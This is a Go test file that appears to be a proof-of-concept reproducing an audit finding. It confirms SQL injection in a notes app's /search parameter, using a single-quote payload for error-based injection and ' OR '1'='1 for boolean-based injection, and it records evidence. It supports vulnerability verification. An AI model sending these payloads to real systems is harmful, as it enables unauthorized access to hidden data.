package poc

import (
	"net/url"
	"testing"
)

// TestSQLInjectionSearch reproduces fnd_fd068678 (error-based and
// boolean-based SQL injection in the /search?q parameter).
func TestSQLInjectionSearch(t *testing.T) {
	// Baseline: a legitimate filtered search returns only the matching note.
	base := getRaw(t, "/search", url.Values{"q": {"Welcome"}}.Encode())
	writeEvidence(t, "sqli_baseline.txt", base)
	if base.Status != 200 {
		t.Fatalf("baseline status = %d, want 200", base.Status)
	}
	if !containsFold(base.Body, "Welcome") {
		t.Fatalf("baseline missing Welcome note: %q", base.Body)
	}

	// Error-based: a single quote is concatenated into SQL and raises a
	// server-side SQL error surfaced to the client.
	errResp := getRaw(t, "/search", url.Values{"q": {"'"}}.Encode())
	writeEvidence(t, "sqli_error_based.txt", errResp)
	if errResp.Status != 500 {
		t.Fatalf("error-based status = %d, want 500 (body=%q)", errResp.Status, errResp.Body)
	}
	if !containsFold(errResp.Body, "sql error") {
		t.Fatalf("error-based body missing SQL error: %q", errResp.Body)
	}

	// Boolean-based: an OR injection bypasses the filter and returns every
	// note, including the hidden "TODO" note.
	boolResp := getRaw(t, "/search", url.Values{"q": {"' OR '1'='1"}}.Encode())
	writeEvidence(t, "sqli_boolean_based.txt", boolResp)
	if boolResp.Status != 200 {
		t.Fatalf("boolean-based status = %d, want 200", boolResp.Status)
	}
	for _, want := range []string{"Welcome", "TODO"} {
		if !containsFold(boolResp.Body, want) {
			t.Fatalf("boolean-based body missing note %q: %q", want, boolResp.Body)
		}
	}

	t.Logf("SQLi confirmed: ' -> HTTP 500 SQL error; ' OR '1'='1 -> all notes returned")
}
